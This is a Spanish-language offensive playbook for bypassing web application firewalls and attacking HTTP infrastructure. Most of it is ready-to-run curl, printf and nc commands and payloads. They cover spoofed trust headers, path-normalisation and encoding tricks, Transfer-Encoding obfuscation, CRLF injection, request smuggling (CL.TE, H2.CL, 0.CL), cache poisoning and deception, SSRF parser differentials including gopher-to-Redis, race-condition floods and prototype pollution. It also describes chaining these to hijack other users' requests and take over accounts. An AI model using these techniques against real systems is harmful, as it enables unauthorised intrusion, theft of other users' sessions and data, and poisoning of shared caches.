# BYPASS MATRIX & HTTP AVANZADO — dosier completo de evasión y protocolo

> Cuándo abrir este dosier (en vez de quedarse en `web-app.md`): WAF/CDN/proxy bloquea con
> 403/406 desproporcionado, challenge JS, cuerpo recortado o respuestas incoherentes;
> sospecha de desync/smuggling; caché/CDN en medio; o necesitas la técnica avanzada
> exacta (H2.CL/H2.TE, 0.CL, tunnelling, cache deception, differentials de parser).
> Regla previa obligatoria: identificar la capa que bloquea (§B0) — cada vendor muere por
> familias distintas. Oráculo SIEMPRE por contenido recuperado (R39): el 200 a secas puede
> ser la página del propio WAF/challenge, no el origen.

## B0 — Fingerprint de la capa que bloquea (siempre primero)

```bash
curl -sI https://T/ | grep -iE 'server|via|cf-|x-cache|x-amz|x-varnish|set-cookie|x-powered'
curl -s -o /dev/null -w '%{http_code} %{size_download}\n' https://T/   # baseline de tamaño para deltas
```

| Firma observada | Capa | Consecuencia para el bypass |
|---|---|---|
| Cookie `cf_clearance`, `Server: cloudflare`, challenge JS | Cloudflare | El 200 del challenge rompe el oráculo: validar con contenido propio. `X-Forwarded-For` no engaña si el origen usa `CF-Connecting-IP` |
| Cookies `AWSELB`/`awsalb`, `x-amzn-*`, `Server: AmazonS3`/`CloudFront` | AWS | Probar F1 y, si se conoce el LB interno, el pool directo (a menudo sin WAF) |
| Página 403 con `ModSecurity`/`NOINDEX`/`bw` | ModSecurity CRS | Paranoia alta: matar por fragmentación (F6) y obfuscation de TE (F7), no por payload entero |
| Cookie `BIGipServer*` | F5 BIG-IP | Persistencia por cookie; el miembro del pool puede servir la ruta sin WAF delante |
| Cookies `incap_ses*`/`VisistInfo*` | Imperva | Payload-splitting (F6) antes que encoding |
| `X-Akamai-Gateway`, `X-Akamai-Request-ID` | Akamai | Family-first: F2/F3 (normalización) suelen abrir |
| `X-Varnish`, `X-Cache: HIT/MISS`, `CF-Cache-Status`, `X-Cache-Key`, `Age` | Caché/CDN | Ir a §B3 (poisoning vs deception) ANTES del fuzzing: el envenenamiento persiste entre usuarios |
| `Server: nginx`/`gunicorn`/`Werkzeug` sin capas más | Origen directo | Saltar a F2 (normalización) y §B2 (smuggling) |

## B1 — Matriz de bypass WAF/proxy (familias ordenadas — probar EN ORDEN)

Cada familia mata una clase de filtrado distinta. Dentro de una familia se itera payload a
payload; si familia entera no produce **delta de contenido**, se pasa a la siguiente. Nunca
declarar «WAF inviable» sin haber pasado por F1–F9.

### F1 — Headers de enrutado/confianza (el origen confía en lo que el front dice)

```bash
for h in 'X-Forwarded-For: 127.0.0.1' 'X-Forwarded-For: 10.0.0.1' 'X-Real-IP: 127.0.0.1' \
         'X-Originating-IP: 127.0.0.1' 'X-Remote-IP: 127.0.0.1' 'X-Client-IP: 127.0.0.1' \
         'True-Client-IP: 127.0.0.1' 'X-Custom-IP-Authorization: 127.0.0.1'; do
  curl -s -o /dev/null -w "%{http_code} $h\n" -H "$h" URL; done
for h in X-Original-URL X-Rewrite-URL X-Forwarded-Host X-Host X-Forwarded-Server; do
  curl -s -o /dev/null -w "%{http_code} $h\n" -H "$h: /admin" URL; done   # reescritura de ruta en el front
```
`X-Original-URL`/`X-Rewrite-URL` funcionan cuando el front reescribe la ruta ANTES de que el
WAF la vea: la regla bloquea `/FUZZ` pero el origen sirve otra cosa. IP interna en
`X-Forwarded-For` = «local» para lógicas de admin por IP.

### F2 — Normalización de ruta (WAF y origen parsean el path DISTINTO)

| Servidor/capa | Comportamiento | Vector que abre |
|---|---|---|
| Tomcat/JBoss/WildFly | `;param` se recorta ANTES de normalizar | `/api/..;/admin`, `/admin;foo=bar` |
| Spring Boot (embebido Tomcat/Netty) | ídem; además gates por path | `/actuator;f=bar/env`, `/..;/actuator/env` |
| nginx (proxy_pass con URI) | NO resuelve `..` cuando la URI viene en proxy_pass; `merge_slashes` colapsa `//` | `--path-as-is` + `../` literal; `//admin` |
| Apache httpd | `mod_normalize` resuelve tras recibir; `AllowEncodedSlashes` decide `%2f` | `%2e%2e%2f`, `/./admin` |
| IIS | `%u002e` (unicode encoding), `;` en path | `/admin%u002e`, `/..%;/admin` |
| WAF en medio | a menudo NO normaliza lo que el origen sí | cualquier divergencia de esta tabla |

```bash
curl -s -o /dev/null -w '%{http_code}\n' URL'..;/admin'        # Tomcat: ..;/ salta el prefijo
curl -s -o /dev/null -w '%{http_code}\n' URL'%2e%2e%2fadmin'   # doble encoding del separador
curl -s -o /dev/null -w '%{http_code}\n' URL'admin/'           # trailing slash
curl -s -o /dev/null -w '%{http_code}\n' URL'/%61dmin'         # encoding del primer char
curl -s -o /dev/null -w '%{http_code}\n' URL'ADMIn'            # case (WAFs a veces case-sensitive)
curl -s --path-as-is -o /dev/null -w '%{http_code}\n' URL'../admin'   # que curl NO colapse ../
```

### F3 — Encoding del payload

`%252e%252e%252f` (doble), `%u002e` (IIS), `+`↔`%20` intercambiables en query, overlong
UTF-8 (`%c0%ae`), y charset mentado: el WAF decripta UNA vez, el origen dos. Probar también
el payload entero URL-encoded cuando el filtro matchea texto plano.

### F4 — Método y transporte

```bash
for m in GET POST HEAD OPTIONS TRACE PATCH PUT DELETE PROPFIND; do
  curl -s -o /dev/null -w "%{http_code} $m\n" -X $m URL; done
curl -s -o /dev/null -w '%{http_code}\n' -H 'X-HTTP-Method-Override: GET' -X POST URL  # override
curl -s -o /dev/null -w '%{http_code}\n' -H 'X-Method-Override: PUT' URL
curl -s -o /dev/null -w '%{http_code}\n' --http1.0 URL          # HTTP/1.0: sin chunked, sin host
```
El override (`X-HTTP-Method-Override`, `_method` en body form) engaña a filtros que solo
miran el verbo de la línea de petición. TRACE revela headers internos (y a veces XSS via TRACE).

### F5 — Differential de Content-Type (el WAF solo parsea unos tipos)

Mismo payload, otro envoltorio: `application/x-www-form-urlencoded` → `multipart/form-data`
(con boundary), → `application/json`, → `text/plain`. Muchos WAF inspeccionan solo
urlencoded/JSON y dejan pasar el resto hacia el origen, que sí parsea. Variantes:
`charset=utf-7bit`/`utf-16` en el header, y boundary con saltos de línea dentro.

### F6 — Fragmentación del payload

- Parte el payload en dos requests si el flujo lo permite (el WAF a veces solo matchea
  patrones completos por petición).
- Comentarios intra-payload: `/**/` entre tokens SQL, `/*!50000 ... */` (MySQL versionado).
- Whitespace intercalado: `%09` `%0a` `%0d` dentro de palabras clave (`SE%09LECT`, `UNI%0ON`).
- Case randomization: `SeLeCt`.
- **HPPO** (HTTP Parameter Pollution): `?id=1&id=2` (el origen usa el primero o el último
  según stack; el WAF evalúa solo uno), `?id=1,2` (split por coma en filtros Java/PHP),
  `?id[]=1` (array en vez de escalar).

### F7 — Obfuscation de Transfer-Encoding (cuando el filtro mira TE pero el origen lo parsea)

| # | Variante | Efecto típico |
|---|---|---|
| 1 | `Transfer-Encoding: chunked` | baseline |
| 2 | `Transfer-Encoding:\tchunked` (tab tras los dos puntos) | front no matchea |
| 3 | `Transfer-Encoding : chunked` (space antes de `:`) | front no matchea |
| 4 | `Transfer-Encoding: xchunked` | some prefijos |
| 5 | `Transfer-Encoding: chunked, chunked` / `chunked, identity` | listas duplicadas |
| 6 | `\nTransfer-Encoding: chunked` (LF suelto antes del header) | front lo ignora, origen lo ve |
| 7 | `TRANSFER-ENCODING: CHUNKED` | case |
| 8 | `Transfer-Encoding: chunked` + `Content-Length` BOTH presentes | dual-spec: el desync nace aquí (§B2) |

### F8 — CRLF injection (salto de línea dentro de value)

```bash
curl -sI URL'/%0d%0aX-Injected:%20yes'          # header extra en la respuesta = inyección
curl -sI URL'redirect%0d%0aSet-Cookie:%20pwn=1' # response splitting / veneno de caché
```
Si el valor reflejado no se sanea: header injection → session fixation forzada, veneno de
caché (§B3), y en algunos stacks salto de cuerpo completo (respuesta dividida).

### F9 — Miscelánea de filters

Null byte `%00` (corta strings en C), polyglot de archivo (firma de imagen + payload —
ver upload en `web-app.md`), `Transfer-Encoding` raro como transporte, y el comodín:
repetir la petición por una ruta DIRECTA al origen si se conoce (LB interno, IP del pool,
vhost del §B1-F1).

**Oráculo anti-FP de toda la matriz**: un bypass se confirma por CONTENIDO distinto
recuperado (marca propia en la respuesta), nunca por el 200 a secas (R39). Anotar qué
familia abrió — alimenta el fingerprint de §B0 para el próximo target del mismo vendor.

## B2 — Desync endgame: smuggling, H2, 0.CL y tunnelling

> Banco de certificación loopback: `python -B resources/scripts/smuggle_probe.py --self-test`
> certifica la mecánica CL.TE (oráculo de contenido P2 + control negativo R39 + timing mudo P1)
> antes de salir a campo; `--probe HOST[:PORT]` imprime la tabla sonda|señal|veredicto.
> Secuencia fija completa (P1–P7) en `resources/recipes/KB-SMUGGLE-01.md`.

Matriz completa de vectores (front-end → back-end):

| Vector | Front parsea | Origen parsea | Payload clave | Detección |
|---|---|---|---|---|
| CL.TE | Content-Length | Transfer-Encoding | `CL` corto + cuerpo chunked que desborda | timing / siguiente petición secuestrada |
| TE.CL | Transfer-Encoding | Content-Length | chunk terminator dentro del CL | error-based / response stealing |
| TE.TE | ambos TE | obfuscation (§B1-F7) | `xchunked`, TE duplicado | firma de error distinta |
| H2.CL | length implícito H2 | CL inyectado | header `content-length` en petición H2 | desync al degradar a H1 |
| H2.TE | strip/length H2 | chunked | header `transfer-encoding: chunked` en H2 | ídem |
| CRLF-en-H2 | offsets binarios | delimitador `\r\n` | `foo: bar\r\nTransfer-Encoding: chunked` como VALUE | header extra en el origen |
| Split en headers | H2 | H1 | `foo: bar\r\n \r\n GET /admin HTTP/1.1\r\n Host: T` | GET también se parte |
| 0.CL | ignora CL | procesa CL | front descarta CL que el origen honra | exige gadget de early-response + doble desync |
| Tunnelling | — | — | petición completa dentro de otra (H2) | funciona SIN reuso de conexión |

Detección canónica (timing) — CL.TE:

```bash
# El origen (TE) espera el terminador chunked; si el CL del front lo corta antes,
# la conexión queda a media petición y la siguiente respuesta tarda el timeout.
printf 'POST / HTTP/1.1\r\nHost: %s\r\nContent-Type: application/x-www-form-urlencoded\r\nContent-Length: %d\r\nTransfer-Encoding: chunked\r\n\r\n0\r\n\r\n' "$T" "$((5+1))" |
  timeout 10 nc T 80 -q -   # respuesta ~10s = desync CL.TE confirmado por timing
```

H2.CL y H2.TE — forzar H2 aunque el server NO lo anuncie (hidden HTTP/2 support):

```bash
curl -s --http2 -o /dev/null -w '%{http_version}\n' https://T/    # ¿2? entonces hay surface H2
# H2.CL: inyectar content-length contradictorio en la petición H2 (el front usa la longitud
# implícita H2; el origen H1 usa TU header → desync). H2.TE: inyectar
# transfer-encoding: chunked que el front Should-strip y no lo hace.
```

Secuencia completa de explotación (payloads literales, oráculo y gotchas):
`resources/recipes/KB-SMUGGLE-01.md`.

Impactos encadenables del desync (todos demostrados en la literatura 2021-2026):
secuestrar la petición de OTRO usuario (cookies incluidas) → bypass de control frontal
(el WAF nunca ve lo secuestrado) → reflected XSS en segunda víctima → open redirect a
partir de redirect on-site → veneno de caché persistente → **response queue poisoning**
(robar respuestas ajenas una a una = takeover de cuenta y de sitio entero) → tunnelling
para filtrar headers internos (`X-Internal-...`) incluso sin reuso de conexión.

## B3 — Caché: poisoning vs deception (clases DISTINTAS, no confundir)

| Aspecto | Cache Poisoning | Cache Deception |
|---|---|---|
| Objetivo | servir contenido MALICIOSO a todos | robar datos autenticados de la víctima |
| Quién dispara | el atacante (petición con veneno unkeyed) | la víctima (visita la URL craftada) |
| Qué se cachea | respuesta controlada por el atacante | respuesta autenticada de la víctima |
| Señal | contenido inyectado inesperado en la respuesta | contenido privado accesible sin sesión |

Inputs NO unkeyed (candidatos a veneno): la mayoría de headers (`X-Forwarded-Host`,
`X-Forwarded-Server`, `X-Original-URL`, `X-Host`, `X-Forwarded-For`), a veces cookies,
cuerpo en GET. Inputs unkeyed que el ORIGEN sí usa = veneno garantizado si hay reflejo.

```bash
# Sonda de veneno: header que el cache no usa en la key pero el origen sí
curl -s https://T/ -H 'X-Forwarded-Host: evil.test' | grep -o 'evil.test'   # ¿refleja?
# tras el veneno, pedir SIENDO OTRO cliente (misma IP, sin header):
curl -s https://T/ | grep -o 'evil.test'    # ¿persiste? = poison [B] ligadura
```

Ataques finos:
- **Vary attack**: `Vary: User-Agent`/`Accept-Encoding` fragmenta la key — envenena una
  variante y solo la sirve a usuarios con ese UA; a veces el WAF/CDN normaliza el Vary y
  la key colapsa (descubrir con `Vary:` observada vs la que sirve el origen).
- **Fat GET / parameter cloaking**: parámetros que el origen usa pero la key ignora
  (`?debug=1`, `?utm_source=`) → veneno por query string.
- **Cloudflare Cache Deception Armor** (defensa 2024): cachea solo paths que ACABAN en
  extensión estática. Bypass (Kettle, path-normalization WCD): `/cart;/.js`, `/cart%23.js`,
  `/cart/..;/x.js` — el cache ve `.js` al final, el origen resuelve otra ruta dinámica.
- **Oráculo**: veneno confirmado = segunda petición SIN el header recibe el contenido
  inyectado (ligadura [B] + control negativo [C]: sin veneno, respuesta limpia).

## B4 — Differentials de parser más allá del WAF

**SSRF — el parser de URL del origen vs el tuyo** (cada differential es un bypass de
allowlist/blocklist):

| Truco | Parser A ve | Parser B ve |
|---|---|---|
| `http://good.com\@evil.com` | host `good.com` | host `evil.com` (backslash) |
| `http://evil.com@good.com` | userinfo `evil.com` | host `good.com` |
| `http://2130706433/` · `http://0x7f.0.0.1` · `http://0177.0.0.1` | — | todos = 127.0.0.1 (decimal/hex/octal) |
| `http://[::1]` · `http://[::]` | — | localhost IPv6 |
| `http://0` · `http://0.0.0.0` | — | 0.0.0.0 = cualquier binding local |
| `hTTp://` · `HTTP://` | case-sensitive vs no | bypass de prefijos |
| redirect 301 a otro host | validación pre-redirect | validación post-redirect |

Probar siempre la MISMA URL contra el validador y contra el fetcher real: si difieren,
hay differential. Esquemas además de `http/https`: `file://`, `gopher://` (Redis RCE),
`dict://`, `ftp://` según librería.

**Rutas**: la tabla de F2 aplica igual dentro del origen (LFI con `..;/`, doble encoding
del separador cuando el WAF filtró `%2f`).

## B5 — Condiciones de carrera y contaminación (lógica avanzada)

**Race conditions** — el bug que el oráculo secuencial nunca ve:

```bash
# N peticiones paralelas al mismo recurso con EL MISMO estado inicial:
for i in $(seq 1 20); do curl -s -o /dev/null "http://T/coupon?code=UNICO" & done; wait
# oráculo [A]: delta de estado (saldo/cupos/inventario) vs una petición sola.
# Si 20 paralelas gastan 1 cupón → race. Reproducir ×2 conservando traces (R39).
```
Herramientas: Burp Single Packet Attack (Kettle, DEF CON 2023 — un solo paquete, race
garantizada), Turbos Intruder, `--parallel` de ffuf para campaigns. Family de bugs:
doble gasto (cupones/gift cards), doble redemption, TOCTOU de precio (cart-TOCTOU:
cambiar el precio entre añadir y pagar), OTP validate race, account-create race.

**Prototype pollution** — sinks JS que mergean input no confiado:

```bash
# Sonda: inyectar __proto__ y verificar efecto aguas abajo (no en la respuesta):
curl -s -X POST -H 'Content-Type: application/json' \
  -d '{"__proto__":{"polluted":"7331"},"x":1}' https://T/endpoint
# oráculo: un endpoint que luego renderice object.prototype.polluted (o comportamiento
# distinto en plantillas/config) confirma la contaminación. Sinks típicos: lodash.merge,
# qs, express default, plantillas que leen config global.
```

**Máquina de estados / idempotencia**: repetir la misma acción dos veces (doble submit,
replay de request autenticado) y diffar el estado — bugs de idempotencia viven aquí
(mismo patrón que el race: oráculo [A] delta-de-estado).

## B6 — Regla de decisión (qué familia, cuándo)

```
403/challenge con fingerprint de vendor  → §B0 fingerprint → F1 (headers) → F2 (normalización)
                                          → F5/F6 (content-type/fragmentación) → resto
Body recortado / 400 tras WAF            → F7 (TE obfuscation) → F4 (método/transporte)
Proxy/CDN/LB delante + raro              → §B2 (timing CL.TE → H2 → 0.CL → tunnelling)
Caché/CDN + contenido ajeno persistente  → §B3 (unkeyed sonda → Vary → Armor bypass)
Filtro de URL en SSRF/redirect           → §B4 (differential parser table)
Lógica de negocio con estado/cupos       → §B5 (race ×20 → prototype pollution → idempotencia)
Nada abre                                → ruta directa al origen (LB interno/vhost/IP pool)
                                          → negative finding documentado con familia agotada
```

Cierre obligatorio: la familia que ABRIÓ se anota en el registro (alimenta fingerprint de
vendor y negative findings); el 200 sin contenido propio NO cuenta como bypass (R39).
